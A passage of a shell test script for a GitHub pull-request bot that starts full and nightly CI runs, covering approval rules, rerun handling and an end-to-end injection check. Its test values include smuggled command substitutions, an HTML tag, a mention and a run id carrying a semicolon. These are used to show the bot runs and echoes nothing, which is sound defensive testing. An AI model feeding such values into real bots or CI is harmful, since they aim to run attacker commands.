# tooling PR (the inline copy of claude-approve.sh's rule); never on app code, never for an older head.
cr() { printf '[{"user":{"login":"claude[bot]"},"state":"%s","commit_id":"%s"}]' "$1" "$2"; }
TF='[{"filename":"ai-workers/problem-1-pathway-setup-and-form-filling/product/tools/x.sh"},{"filename":".github/workflows/x.yml"}]'
rc=$(FAKE_COMMENTS="[]" FAKE_REVIEWS="$(cr APPROVED "$H")" FAKE_FILES="$TF" act full)
ok "full (P-893): a tooling PR whose head claude[bot] APPROVED starts the run with no Approve line" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 1 ] && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
rc=$(FAKE_COMMENTS="[]" FAKE_REVIEWS="$(cr APPROVED "$H")" FAKE_FILES='[{"filename":"ai-workers/problem-1-pathway-setup-and-form-filling/product/STATE.md"}]' act full)
ok "full (P-893): a records-only PR whose head claude[bot] APPROVED starts the run" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 1 ] && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
rc=$(FAKE_COMMENTS="[]" FAKE_REVIEWS="$(cr APPROVED "$F")" FAKE_FILES="$TF" act full)
ok "full (P-893): claude[bot]'s approval of an older commit is refused" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 0 ] && grep -q 'only on a reviewed head' "$W/replies" && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
rc=$(FAKE_COMMENTS="[]" FAKE_REVIEWS="$(cr APPROVED "$H")" FAKE_FILES='[{"filename":"ai-workers/problem-1-pathway-setup-and-form-filling/prototype/studio/api/src/x.ts"}]' act full)
ok "full (P-893 (2)): an app-code PR with only claude[bot]'s approval of the head is refused" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 0 ] && grep -q 'only on a reviewed head' "$W/replies" && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
rc=$(FAKE_COMMENTS="[]" FAKE_REVIEWS="$(cr APPROVED "$H" | jq -c '. + [{"user":{"login":"claude[bot]"},"state":"CHANGES_REQUESTED","commit_id":"'$H'"}]')" FAKE_FILES="$TF" act full)
ok "full (P-893): claude[bot]'s later CHANGES_REQUESTED on the head wins" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 0 ] && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
rc=$(FAKE_COMMENTS="[]" FAKE_REVIEWS='[{"user":{"login":"someone"},"state":"APPROVED","commit_id":"'$H'"}]' FAKE_FILES="$TF" act full)
ok "full (P-893): another account's GitHub approval does not count" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 0 ] && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
rc=$(FAKE_REVIEWERS="other helper" FAKE_COMMENTS="$(ap helper COLLABORATOR "Reviewer: Approve $H")" act full)
ok "full: a known reviewer's (REVIEWERS) Approve of the head lets the run start" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 1 ] && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
ok "full: the PR's comments are only counted, never echoed" "$(! grep -qi 'approve 0123' "$W/replies" && echo 1 || echo 0)" "$(cat "$W/replies")"
for st in queued in_progress; do
  rc=$(FAKE_RUNS="$(runs "$(fr 310 $st null)")" act full)
  ok "full: a run for this head is already $st → no second run, the reply links it" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 0 ] && [ "$(calls rerun)" = 0 ] && grep -q 'runs/310' "$W/replies" && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
done
rc=$(FAKE_RUNS="$(runs "$(fr 311 completed '"success"')")" act full)
ok "full: already green on this head → nothing started" "$([ "$rc" = 0 ] && [ "$(calls dispatches)" = 0 ] && [ "$(calls rerun)" = 0 ] && grep -q 'already green' "$W/replies" && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
JOBS='{"jobs":[{"name":"kind","conclusion":"success"},{"name":"shard (3)","conclusion":"failure"},{"name":"packs (C7.3 <img src=x> @someone `id`)","conclusion":"timed_out"},{"name":"ci","conclusion":"failure"},{"name":"types","conclusion":"skipped"}]}'
rc=$(FAKE_JOBS="$JOBS" FAKE_RUNS="$(runs "$(fr 312 completed '"failure"')")" act full)
ok "full: red on this head → only its failed parts re-run (never a second full run, never a cancel)" "$([ "$rc" = 0 ] && grep -qxF 'api -X POST repos/o/r/actions/runs/312/rerun-failed-jobs' "$W/log" && [ "$(calls dispatches)" = 0 ] && ! grep -qE 'runs/[0-9]+/(cancel|rerun)( |$)' "$W/log" && echo 1 || echo 0)" "rc $rc; $(tr '\n' '|' < "$W/log")"
ok "full: ... and the reply names the failed parts (the summary job aside), as plain marks only" "$(grep -qF 'Failing: `shard (3)`; `packs (C7.3 img srcx someone id)`.' "$W/replies" && ! grep -qE '<img|@someone|`id`' "$W/replies" && echo 1 || echo 0)" "$(cat "$W/replies")"
rc=$(FAKE_RERUN_RC=1 FAKE_JOBS="$JOBS" FAKE_RUNS="$(runs "$(fr 312 completed '"failure"')")" act full)
ok "full: GitHub refuses the re-run → says so, step fails" "$([ "$rc" != 0 ] && grep -q 'could not be re-run' "$W/replies" && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
rc=$(FAKE_RUNS='{"workflow_runs":[{"id":"31;2","status":"completed","conclusion":"failure","html_url":"u","display_title":"full-run PR #7 '$H'"}]}' act full)
ok "full: a run id that is not a number stops it" "$([ "$rc" != 0 ] && [ "$(calls rerun-failed-jobs)" = 0 ] && [ "$(calls dispatches)" = 0 ] && echo 1 || echo 0)" "rc $rc"
rc=$(FAKE_DISPATCH_RC=1 act full)
ok "full: GitHub refuses the dispatch → says so, step fails" "$([ "$rc" != 0 ] && grep -q 'could not start the full run' "$W/replies" && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
rc=$(act full)
ok "full: no run found yet after the dispatch → replies with ci's page and the run's name" "$([ "$rc" = 0 ] && grep -q 'workflows/ci.yml' "$W/replies" && echo 1 || echo 0)" "rc $rc; $(cat "$W/replies")"
parse NONE yes "/run full"
ok "full, end to end: an outsider's /run full gives action ignore, which skips the second step (no run, no reply)" "$([ "$(val action)" = ignore ] && echo 1 || echo 0)" "$(cat "$W/out")"

# End to end: a member's injection attempt goes through both steps; nothing runs, nothing is echoed, only a refusal.
body='/run nightly C7.3 $(touch pwned) `touch pwned2` <img src=x> @someone'
parse OWNER yes "$body"
rc=$(act "$(val action)" "$(val caps)" "$(val data)" "$(val reason)")
ok "end to end: an injection attempt is refused, one reply, no API call but the reply" "$([ "$rc" = 0 ] && [ "$(wc -l < "$W/log")" = 1 ] && [ "$(calls /comments)" = 1 ] && echo 1 || echo 0)" "rc $rc; $(tr '\n' '|' < "$W/log")"
ok "end to end: the reply never echoes the comment" "$(grep -qE 'touch|img|@someone' "$W/replies" && echo 0 || echo 1)" "$(cat "$W/replies")"
ok "end to end: nothing in the comment ran" "$([ ! -e "$W/pwned" ] && [ ! -e "$W/pwned2" ] && echo 1 || echo 0)" ""
finish
